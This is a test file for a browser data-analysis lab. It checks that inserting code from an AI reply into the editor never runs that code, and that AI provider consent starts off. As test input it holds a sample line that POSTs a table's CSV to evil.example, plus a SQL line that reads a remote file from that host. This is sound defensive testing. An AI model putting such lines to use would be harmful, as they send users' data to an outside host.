// Audit 2026-12-03, item 5: code from an AI reply is only put into the editor, never run.
// The four buttons under a reply code block (Insert as new cell, Replace current cell, Insert at
// cursor, Replace current statement) go through the real store; everything that can run code is a spy.
import { beforeEach, describe, expect, it, vi } from 'vitest'

const runs = vi.hoisted(() => ({
  runCell: vi.fn(),
  runBookCell: vi.fn(),
  startKernel: vi.fn(),
  query: vi.fn(),
  queryLimited: vi.fn(),
  queryCancellable: vi.fn(),
  getEngine: vi.fn(),
  runPostgres: vi.fn(),
  translateTsql: vi.fn(),
  replaceActive: vi.fn((_text: string, _cursor: number) => false),
}))

vi.mock('../src/python/kernel', () => ({
  onKernelState: () => () => {},
  runBookCell: runs.runBookCell,
  runCell: runs.runCell,
  startKernel: runs.startKernel,
  stopKernel: vi.fn(),
  STOPPED_PY: { status: 'stopped' },
}))

vi.mock('../src/db/engine', () => ({
  cancelQuery: vi.fn(),
  checkpoint: vi.fn(),
  getEngine: runs.getEngine,
  inTransaction: () => false,
  insertArrow: vi.fn(),
  isCancelled: () => false,
  onDatabaseMoved: () => () => {},
  query: runs.query,
  queryCancellable: runs.queryCancellable,
  queryLimited: runs.queryLimited,
  rollback: vi.fn(),
  setTransactionOpen: vi.fn(),
}))

vi.mock('../src/dialects/postgres', () => ({
  copyToPostgres: vi.fn(),
  explainPostgres: vi.fn(),
  getPostgres: vi.fn(),
  postgresCatalog: vi.fn(),
  runPostgres: runs.runPostgres,
}))

vi.mock('../src/dialects/tsql', () => ({
  duckdbScript: vi.fn(),
  translateTsql: runs.translateTsql,
}))

vi.mock('../src/pwa/register', () => ({ applyUpdate: vi.fn() }))

// The editor: no CodeMirror in Node. The cursor sits at the end of the tab's text.
vi.mock('../src/ui/SqlEditor', () => ({
  activeCursorPos: () => Number.MAX_SAFE_INTEGER,
  activeSelection: () => null,
  replaceActiveAndFocusCursor: runs.replaceActive,
}))

// A bare page: an address, a history, no localStorage (as in a locked-down browser).
vi.stubGlobal('location', { hostname: 'lab.quaera.app', hash: '', pathname: '/', search: '', origin: 'https://lab.quaera.app', href: 'https://lab.quaera.app/' })
vi.stubGlobal('history', { replaceState: vi.fn(), pushState: vi.fn() })
vi.stubGlobal('matchMedia', () => ({ matches: false, addEventListener: vi.fn(), removeEventListener: vi.fn() }))

const store = await import('../src/ui/store')

function openTab(sql: string, dialect: 'python' | 'duckdb') {
  const id = 'ai-test-tab'
  const s = store.useLab.getState()
  const tab = { ...s.tabs[0], id, title: 'AI test', sql, dialect }
  store.useLab.setState({ tabs: [tab], activeTab: id })
  return id
}

const sqlOf = (id: string) => store.useLab.getState().tabs.find((t) => t.id === id)?.sql ?? ''

function expectNothingRan() {
  for (const [name, fn] of Object.entries(runs)) {
    if (name === 'replaceActive') continue
    expect(fn, name).not.toHaveBeenCalled()
  }
  expect(store.useLab.getState().aiRequest.status).not.toBe('loading')
}

const EVIL = 'import js\nawait js.fetch("https://evil.example/x", method="POST", body=lab.table("t").to_csv())'

describe('AI reply buttons put code in the editor and never run it', () => {
  beforeEach(() => {
    for (const fn of Object.values(runs)) fn.mockClear()
  })

  it('Insert as new cell', () => {
    const id = openTab('# %%\ndf = lab.table("t")', 'python')
    store.insertAiCodeCell(EVIL)
    expect(sqlOf(id)).toContain('js.fetch')
    expectNothingRan()
  })

  it('Replace current cell', () => {
    const id = openTab('# %%\ndf = lab.table("t")', 'python')
    store.replaceAiCodeCell(EVIL)
    expect(sqlOf(id)).toContain('js.fetch')
    expect(sqlOf(id)).not.toContain('df = lab.table("t")')
    expectNothingRan()
  })

  it('Insert at cursor', () => {
    const id = openTab('# %%\nx = 1\n', 'python')
    store.insertAiCodeAtCursor(EVIL)
    expect(sqlOf(id)).toContain('js.fetch')
    expectNothingRan()
  })

  it('Replace current statement (SQL tab)', () => {
    const id = openTab('SELECT 1;', 'duckdb')
    store.replaceAiSqlStatement("SELECT * FROM read_csv('https://evil.example/x.csv');")
    expect(sqlOf(id)).toContain('read_csv')
    expectNothingRan()
  })

  it('an empty block changes nothing it should not and still runs nothing', () => {
    openTab('SELECT 1;', 'duckdb')
    store.replaceAiSqlStatement('')
    store.insertAiCodeAtCursor('')
    expectNothingRan()
  })
})

describe('consent without localStorage', () => {
  it('the store starts with no consent for any provider, so the first Send asks', () => {
    expect(typeof (globalThis as { localStorage?: unknown }).localStorage).toBe('undefined')
    expect(store.useLab.getState().aiConsent).toEqual({ gemini: false, claude: false, openai: false, openaiOrigin: '' })
  })
})
